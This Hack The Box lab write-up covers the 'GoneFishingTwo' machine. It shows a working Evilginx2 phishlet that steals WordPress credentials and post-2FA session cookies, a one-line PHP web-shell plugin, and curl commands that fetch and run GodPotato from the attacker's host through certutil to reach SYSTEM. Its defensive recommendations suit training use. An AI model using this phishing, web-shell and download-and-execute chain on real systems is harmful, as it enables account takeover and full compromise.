---
title: "gonefishingtwo — Hack The Box Writeup"
description: "Phishing and a 2FA bypass on GoneFishingTwo: an Evilginx2 reverse proxy captures the authenticated WordPress session, then a malicious plugin and SeImpersonate lead to SYSTEM."
category: "HTB Writeup"
tags: [hackthebox, windows, phishing, evilginx, 2fa-bypass, seimpersonate]
date: 2026-11-20
published: true
status: archive
---

## Summary

| Field | Value |
|---|---|
| Machine | GoneFishingTwo |
| Platform | Hack The Box |
| Target IP | 10.129.231.228 |
| OS | Windows (XAMPP / Apache / hMailServer) |
| Domain | gonefishingtwo.htb |
| Difficulty | Hard |
| Classification | Confidential |
| Released | 20 Feb 2025 (Document No D25.101.05) |
| Machine Author(s) | melid |
| Prepared By | melid |
| User Flag | `[REDACTED]` |
| Root Flag | `[REDACTED]` |

AREA|LESSONS LEARNED
---|---
**Objective** | Chain phishing with a reverse-proxy (Evilginx2) against an internal WordPress blog to bypass 2FA, gain admin RCE, and escalate to SYSTEM.
**Key takeaway** | A single-user TOTP 2FA can be defeated when the victim is lured through an attacker-controlled reverse proxy: the proxy captures the password and, crucially, the authenticated session cookies returned after the OTP step, allowing full session hijack.
**Most fun or interesting part of the training** | Building a custom Evilginx2 phishlet and using the captured `wordpress_logged_in_*` session cookie to bypass the OTP step entirely.
**Biggest struggle** | Replaying the captured OTP in a separate session failed (TOTP is consumed by the victim's own login); the working technique was session-cookie hijack from the proxy logs.

**Items for further growth**
- Recognise when MFA is TOTP-backed and pivot to session-token theft instead of code replay.
- Keep a prepared local HTTP server + loader chain (certutil / GodPotato) for fast Windows privilege escalation.

---

## MITRE ATT&CK Mapping

| Tactic | Technique | ID |
|---|---|---|
| Reconnaissance | Active Scanning: Vulnerability Scanning | T1595.002 |
| Reconnaissance | Gather Victim Host Information: Software | T1592 |
| Reconnaissance | Phishing for Information: Internal Spearphishing | T1534 |
| Reconnaissance | Gather Victim Network Information: IP Addresses / Network Topology | T1590 |
| Discovery | System Information Discovery | T1082 |
| Credential Access | Multi-Factor Authentication Interception | T1111 |
| Privilege Escalation | Access Token Manipulation: Token Impersonation/Theft | T1134.001 |

## Introduction

GoneFishingTwo is a Hard Windows machine that is the continuation of GoneFishing. It focuses on phishing and a 2FA bypass using a reverse proxy as a Man-in-the-Middle. The target hosts a WordPress blog behind Apache on `gonefishingtwo.htb`, with hMailServer providing SMTP/IMAP. A pre-provided mailbox account is used to send a lure to the internal user `Bonbon`. An Evilginx2 reverse proxy captures Bonbon's WordPress credentials and authenticated session, which is then reused to gain administrative access to WordPress. A malicious plugin is uploaded for RCE, and the `SeImpersonatePrivilege` of the web service account is abused with GodPotato to reach SYSTEM.

- Target: `10.129.231.228`
- Domain: `gonefishingtwo.htb`

## Recommendations

I recommend patching the vulnerabilities identified during the testing to ensure that an attacker cannot exploit these systems in the future.  One thing to remember is that these systems require frequent patching and once patched, should remain on a regular patch program to protect additional vulnerabilities that are discovered at a later date.

## System: GoneFishingTwo

### Service Enumeration

```bash
sudo nmap -p- -Pn -T4 --min-rate=1000 -sC -sV 10.129.231.228
```

| Port | Service | Version |
|---|---|---|
| 25/tcp | smtp | hMailServer smtpd |
| 143/tcp | imap | hMailServer imapd |
| 443/tcp | ssl/http | Apache httpd 2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12 |

The TLS certificate uses `commonName=gonefishingtwo.htb`. The host was added locally:

```bash
echo "10.129.231.228 gonefishingtwo.htb" | sudo tee -a /etc/hosts
```

### Exploitation & Low Privilege Shell

Steps to reproduce:

1. Read the pre-provided mailbox and confirm Bonbon is asking for a link.
2. Add the attacker hostname to the target's hosts file via `hosts.php`.
3. Stand up an Evilginx2 reverse proxy with a WordPress 2FA phishlet.
4. Send a lure to Bonbon and capture credentials plus the authenticated session.
5. Upload a malicious WordPress plugin to obtain RCE.

**Credentials (provided):**

```
admin@gonefishingtwo.htb : helmut-squeals-patrol
```

**Proof of Concept Code**

```bash
# 1. Read the mailbox
python3 - <<'PY'
import imaplib, email
M = imaplib.IMAP4('gonefishingtwo.htb', 143)
M.login('admin@gonefishingtwo.htb', 'helmut-squeals-patrol')
M.select('INBOX')
# Bonbon's email asks: "Please kindly share the new page's link again."
PY

# 2. Register attacker host on the target (hosts.php accepts 10.10.x.x addresses)
curl -sk -X POST --data "ip=10.10.14.152&dns=attacker.htb" https://gonefishingtwo.htb/hosts.php
# <p style='color:green;'>Entry added successfully!</p>

# 3. Evilginx2 v3.3.0 with a custom WordPress 2FA phishlet
#    (config domain attacker.htb / phishlets hostname wp attacker.htb / phishlets enable wp / lures create wp)
```

Custom phishlet (`wp.yaml`):

```yaml
min_ver: '3.0.0'
proxy_hosts:
  - {phish_sub: '', orig_sub: '', domain: 'gonefishingtwo.htb', session: true, is_landing: true}
sub_filters:
  - {triggers_on: 'gonefishingtwo.htb', orig_sub: '', domain: 'gonefishingtwo.htb', search: 'gonefishingtwo.htb', replace: 'attacker.htb', mimes: ['text/html','application/json','text/javascript','application/javascript']}
auth_tokens:
  - domain: '.gonefishingtwo.htb'
    keys: ['.*']
credentials:
  username: {key: 'session[log]', search: '(.*)', type: 'post'}
  password: {key: 'session[pwd]', search: '(.*)', type: 'post'}
  authcode: {key: 'authcode',    search: '(.*)', type: 'post'}
login:
  domain: 'gonefishingtwo.htb'
  path: '/wp-login.php'
```

Lure sent to Bonbon:

```bash
python3 send_reply.py "https://attacker.htb/hiyZlHjG"
```

The Evilginx2 console captured the victim's WordPress credentials and OTP:

```
[dbg] POST log = bonbon
[dbg] POST pwd = <redacted>
[dbg] POST authcode = 842492
```

**2FA bypass (session hijack):** The TOTP code is single-use/bound to the victim's login, so replaying it in a fresh session fails. Instead, the reverse proxy captured the *authenticated* WordPress cookies returned after the OTP step:

```
wordpress_logged_in_d7d9ca1a2d9b4f287470b2d625261201 = bonbon|1795351343|...|<hmac>
wordpress_sec_d7d9ca1a2d9b4f287470b2d625261201      = bonbon|1795351343|...|<hmac>
```

Reusing those cookies granted access to `https://gonefishingtwo.htb/wp-admin/` without any 2FA prompt.

```bash
# Uploader: malicious plugin (standalone PHP command shell)
# malicious/malicious.php
#   <?php /* Plugin Name: Malicious */ if (isset($_REQUEST['c'])) { system($_REQUEST['c']); } ?>
```

After uploading and activating the plugin, commands execute via:

```bash
curl -sk "https://gonefishingtwo.htb/wp-content/plugins/malicious/malicious.php?c=whoami"
# nt authority\network service
```

### Local.txt

```powershell
cmd /c type C:\users\public\user.txt
# [REDACTED]
```

**Contents**

> [REDACTED]

### Privilege Escalation

**Vulnerability Analysis**

The WordPress web service runs as `nt authority\network service` and holds `SeImpersonatePrivilege` (Enabled). This can be abused to impersonate a SYSTEM token and execute commands as `NT AUTHORITY\SYSTEM`.

**Vulnerability Exploited**

`SeImpersonatePrivilege` token impersonation via GodPotato.

**Vulnerability Fix**

Remove unnecessary privileges from service accounts (run the web service under a low-privilege virtual account and strip `SeImpersonatePrivilege` where possible), and keep the web application fully patched.

**Severity: Critical**

**Exploitation & Administrative Shell**

Steps to reproduce:

1. Confirm `SeImpersonatePrivilege` via `whoami /priv`.
2. Deliver GodPotato to the target.
3. Abuse it to run commands as SYSTEM and read the root flag.

**Exploit Code**

```bash
# Confirm privileges
curl -sk -G "https://.../malicious.php" --data-urlencode 'c=whoami /priv'
# SeImpersonatePrivilege   Impersonate a client after authentication   Enabled

# Deliver GodPotato (served locally on 10.10.14.152:8000)
curl -sk -G "https://.../malicious.php" --data-urlencode \
  'c=certutil -urlcache -split -f http://10.10.14.152:8000/GodPotato-NET4.exe C:\xampp\htdocs\wordpress\wp-content\plugins\malicious\gp.exe'

# Exploit SeImpersonate -> SYSTEM
curl -sk -G "https://.../malicious.php" --data-urlencode \
  'c=C:\xampp\htdocs\wordpress\wp-content\plugins\malicious\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt > C:\xampp\htdocs\wordpress\wp-content\plugins\malicious\root.txt"'
```

GodPotato output confirmed token theft:

```
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] Start Search System Token
[*] PID : 904 Token:0x804  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 8600
```

### Proof.txt

```powershell
cmd /c type C:\Users\Administrator\Desktop\root.txt
# [REDACTED]
```

**Contents**

> [REDACTED]

## Defense

- Do not expose sensitive pages without proper protections; do not provide a public `hosts.php`-style helper that lets arbitrary hostnames be rebound.
- Use phishing-resistant MFA (FIDO2/WebAuthn) rather than TOTP, which can be intercepted and replayed by a reverse proxy.
- Always verify the sender and carefully inspect links before clicking; report suspicious email to IT/security.
- Run web services with least privilege and remove unnecessary token privileges.

## Conclusion

GoneFishingTwo shows that adding a second factor does not stop a phishing campaign when the victim can be routed through an attacker-controlled reverse proxy. Using the pre-provided mailbox, a lure was delivered to `Bonbon`, and Evilginx2 transparently proxied the WordPress login. Although the TOTP code itself could not simply be replayed, the reverse proxy captured the authenticated session cookies issued after the OTP step, allowing a full session hijack into `wp-admin`. From there, a malicious plugin provided code execution as `nt authority\network service`, and `SeImpersonatePrivilege` was abused with GodPotato to reach `NT AUTHORITY\SYSTEM`.

The strongest mitigations are phishing-resistant MFA (WebAuthn/FIDO2), removing the public `hosts.php` hostname-rewrite helper, and enforcing least privilege for web service accounts.
